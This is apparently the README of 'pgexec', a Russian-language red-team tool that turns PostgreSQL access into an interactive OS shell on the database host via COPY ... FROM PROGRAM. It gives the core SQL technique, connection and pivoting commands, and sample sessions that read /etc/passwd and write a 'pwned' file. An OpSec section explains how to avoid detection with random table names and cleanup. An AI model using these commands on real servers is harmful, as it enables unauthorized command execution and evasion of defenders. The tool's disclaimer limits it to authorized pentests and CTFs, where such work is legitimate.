# pgexec — терминал через PostgreSQL `COPY ... FROM PROGRAM`

Запустил **один раз** — работаешь как в обычном терминале на узле, где крутится
PostgreSQL, даже если до самого узла **нет прямого сетевого доступа** и
reverse-shell поднять не получается. Единственное условие — есть рабочее
подключение к БД (напрямую или через пивот/SSH-туннель).

Команда выполняется на сервере БД от ОС-пользователя, под которым работает
PostgreSQL (обычно `postgres`), а stdout/stderr читается обратно **по тому же
соединению** — обратный канал не нужен.

> ⚠️ Использовать **только** с письменным разрешением на тестируемую
> инфраструктуру / в CTF. Автор не несёт ответственности за неправомерное
> использование.

---

## Возможности

- **Интерактивный терминал**: один запуск → постоянный цикл команд.
- **Профили подключения**: сохранил один раз — дальше просто `./pgexec.py corp`.
- **Состояние терминала**: `cd`, `pwd`, `export`, `unset` сохраняются между
  командами (эмулируется через префиксы `cd ... && export ...`).
- **Локальные команды**: `!ls` выполняет команду на своей машине (Kali).
- **История команд** через readline (`~/.config/pgexec/history`).
- **One-shot** режим для скриптов: `-c 'id; uname -a'`.
- `--check` — проверка права `COPY FROM PROGRAM`.
- `--random-table` — случайное имя временной таблицы (стелс).
- `--timeout` / `timeout <сек>` — защита от зависших команд.

---

## Требования

- Kali / Linux, Python 3.8+
- `psycopg2` (`pip3 install psycopg2-binary`, если нет)
- Роль PostgreSQL с правом:
  - PG 9.3–10 — **суперюзер**;
  - PG 11+ — **суперюзер** или **`pg_execute_server_program`**.

---

## Принцип работы

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec (id serial primary key, output text);
COPY cmd_exec (output) FROM PROGRAM '<command> 2>&1';
SELECT output FROM cmd_exec ORDER BY id;
```

- `COPY ... FROM PROGRAM` запускает команду через shell на сервере БД.
- `id serial` сохраняет порядок строк вывода.
- `2>&1` подмешивает stderr к stdout.

---

## Установка

```bash
git clone https://github.com/sweetpotatohack/pgexec.git
cd pgexec
chmod +x pgexec.py
```

---

## Быстрый старт

### 1. Сохрани профиль (один раз)

```bash
./pgexec.py --save-profile corp -H 10.10.10.5 -U postgres -W
# или сразу сделать профилем по умолчанию:
./pgexec.py --save-profile default -H 10.10.10.5 -U postgres -W
```

Пароль можно передать так: `-W 'secret'` (сохранится в `~/.config/pgexec/config.json`,
права `0600`), либо просто `-W` — спросит интерактивно. Также работают
`PGPASSWORD` и `~/.pgpass`.

### 2. Запусти терминал

```bash
./pgexec.py corp          # по имени профиля
./pgexec.py               # по профилю default (если задан)
./pgexec.py 'postgresql://u:p@10.10.10.5:5432/postgres'
./pgexec.py -H 10.10.10.5 -U postgres -W
```

Дальше работаешь как в терминале:

```text
postgres@10.10.10.5:/var/lib/postgresql$ id; whoami
uid=26(postgres) gid=26(postgres) groups=26(postgres)
postgres
postgres@10.10.10.5:/var/lib/postgresql$ cd /tmp
postgres@10.10.10.5:/tmp$ pwd
/tmp
postgres@10.10.10.5:/tmp$ ls -la
...
postgres@10.10.10.5:/tmp$ cat /etc/passwd | head -3
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
postgres@10.10.10.5:/tmp$ !ls -la      # локально на Kali
```

### 3. Одна команда (для скриптов)

```bash
./pgexec.py corp -c 'hostname; ip a; ss -lntp'
./pgexec.py -H 10.10.10.5 -U postgres -W -c 'cat /etc/passwd'
```

### 4. Проверка

```bash
./pgexec.py corp --check
```

---

## Управление профилями

```bash
./pgexec.py --list-profiles              # показать профили
./pgexec.py --save-profile prod -H 10.0.0.2 -U postgres -W
./pgexec.py --set-default prod           # prod — профиль по умолчанию
./pgexec.py --delete-profile prod
```

Профили хранятся в `~/.config/pgexec/config.json` (права `0600`).

---

## Встроенные команды терминала

| Команда | Назначение |
|---------|------------|
| `cd [dir]` | Сменить каталог на удалённом узле (состояние сохраняется) |
| `pwd` | Показать текущий каталог |
| `export NAME=VALUE` | Задать переменную окружения для последующих команд |
| `unset NAME` | Удалить переменную окружения |
| `!<cmd>` | Выполнить команду **локально** на своей машине |
| `clear` | Очистить экран |
| `recreate` | Пересоздать временную таблицу |
| `reconnect` | Переподключиться к БД |
| `timeout <сек>\|off` | Лимит на выполнение (`timeout 30`) |
| `table <имя>` | Сменить имя временной таблицы |
| `stderr on\|off` | Подмешивать stderr к выводу (по умолчанию `on`) |
| `help`, `?` | Справка |
| `exit`, `quit`, `\q` | Выход |

Всё остальное — команда ОС, выполняется на удалённом узле.

---

## Опции командной строки

| Опция | Назначение |
|-------|------------|
| `target` | Имя профиля или DSN `postgresql://...` |
| `-H, --host` | Хост PostgreSQL |
| `-p, --port` | Порт (по умолчанию `5432`) |
| `-U, --user` | Пользователь БД |
| `-W, --password` | Пароль; без значения — спросить |
| `-d, --dbname` | База данных (по умолчанию `postgres`) |
| `--sslmode` | `prefer` / `require` / `disable` |
| `--connect-timeout` | Таймаут подключения, сек (по умолчанию `10`) |
| `-c, --command` | Одна команда и выход |
| `-t, --table` | Имя временной таблицы (по умолчанию `cmd_exec`) |
| `--random-table` | Случайное имя таблицы |
| `--timeout` | Обернуть команду в GNU `timeout <сек>` |
| `--stderr-separate` | Не подмешивать stderr |
| `--check` | Проверить подключение и право, затем выйти |
| `--save-profile [NAME]` | Сохранить профиль (по умолчанию `default`) |
| `--delete-profile NAME` | Удалить профиль |
| `--set-default NAME` | Сделать профиль используемым по умолчанию |
| `--list-profiles` | Показать профили |
| `--no-banner` / `--no-color` | Отключить баннер / цвета |

---

## OpSec / детект

На сервере БД остаются:

- временная таблица `<table>` (по умолчанию `cmd_exec`);
- SQL-запросы с телом команды в `postgresql.log` (если включён `log_statement`);
- процессы, запускаемые от ОС-пользователя `postgres`.

Рекомендации:

- используйте `--random-table`;
- меняйте имя таблицы в сессии: `table <новое_имя>`;
- после работы удалите таблицу: `DROP TABLE IF EXISTS <table>;`;
- помните, что команды могут попадать в лог СУБД.

---

## Ограничения / диагностика

- Команды выполняются от пользователя ОС, под которым работает PostgreSQL
  (часто `postgres`, не `root`).
- `permission denied` / `must be superuser` — у роли нет права
  `pg_execute_server_program` (PG 11+) или она не суперюзер (PG ≤10).
- На managed-сервисах (RDS / Aurora / Cloud SQL) `COPY ... FROM PROGRAM`
  обычно запрещён.
- Пустой вывод команды показывается как `(пустой вывод)`.
- Длинные/интерактивные команды могут блокировать соединение — используйте
  `--timeout` / `timeout <сек>`.

---

## Примеры под разные кейсы

```bash
# сбор фактов
./pgexec.py corp -c 'hostname; ip a; ss -lntp'

# чтение файлов, доступных пользователю postgres
./pgexec.py corp -c 'cat /etc/passwd'

# запись файла (если права позволяют)
./pgexec.py corp -c 'echo test > /tmp/pwned.txt'

# через SSH-туннель (пивот)
ssh -L 5432:127.0.0.1:5432 user@pivot -N &
./pgexec.py -H 127.0.0.1 -U postgres -W
```

---

## Лицензия / Disclaimer

Использовать только в рамках authorized red team / internal pentest / CTF.
Автор не несёт ответственности за неправомерное использование.
